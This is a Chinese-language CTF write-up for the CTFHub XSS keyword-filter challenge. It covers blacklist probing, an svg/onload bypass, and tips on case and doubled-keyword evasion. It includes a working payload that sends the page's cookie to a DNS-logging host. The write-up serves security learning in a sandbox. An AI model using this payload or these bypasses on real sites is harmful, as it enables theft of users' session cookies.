---
layout: post
title: CTFHub XSS过滤关键词Writeup
date: "2026-12-02 13:25:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS过滤关键词
- 地址：http://challenge-e85f7f9335f1fcb9.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：关键词过滤绕过、svg标签、DNS外带

## 三、解题思路

页面把name回显到h1，服务端会删掉一批关键词。先用几组对照把黑名单摸出来：script被删、img被删、onerror被删，但onload和svg都还能用。

思路就定了：用svg加onload，payload里不出现任何被拦的词。

## 四、解题步骤

1、摸黑名单。分别提交：

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
```

前两条回显残缺，第三条完整，说明script、img、onerror被拦，svg和onload放行。

2、构造payload：

```
<svg/onload=fetch(`http://`+document.cookie.replace(/[^a-zA-Z0-9]/g,``)+`.你的dnslog域名/`)>
```

这段里没有script、img、onerror任何一个词。

3、把完整URL提交到/submit，等bot访问。

4、刷新dnslog，记录里的子域名去掉非字母数字还原成flag。

5、提交flag。

## 五、踩坑记录

**坑一：黑名单没摸清就写payload**

现象：payload提交后没反应，也不知道是哪个词被删了。

原因：过滤是删词不是报错，页面看不出提示。

解决：一次只放一个关键词，对比回显，逐个排除。

**坑二：用了onerror**

现象：img加onerror的组合失效。

原因：onerror在黑名单里，img也在，双保险全被拦。

解决：换svg和onload，这两个都没被拦。

**坑三：cookie带特殊字符**

现象：外带没记录。

原因：cookie里的花括号和分号让主机名非法。

解决：用replace清理成字母数字。

## 六、问题与解答

**问：怎么快速判断黑名单。**

答：构造最小对照，每个标签、每个事件单独测一次，看回显是否被改写，被改写的就是黑名单成员。

**问：为什么svg能替代img。**

答：svg的onload在解析时就会触发，不需要加载外部资源，而且很多过滤规则只盯着img和script。

**问：标签被删了还能注入吗。**

答：可以试大小写、双写、注释拼接，比如将标签名拆开写，浏览器解析后仍可能还原成原标签。

## 七、总结

1、过滤题的第一步永远是摸规则，不是套payload。
2、黑名单式过滤要找没被收录的标签和事件。
3、外带前先处理数据格式，否则请求发不出去。
4、payload要整体过一遍黑名单，任何一个词命中就前功尽弃。
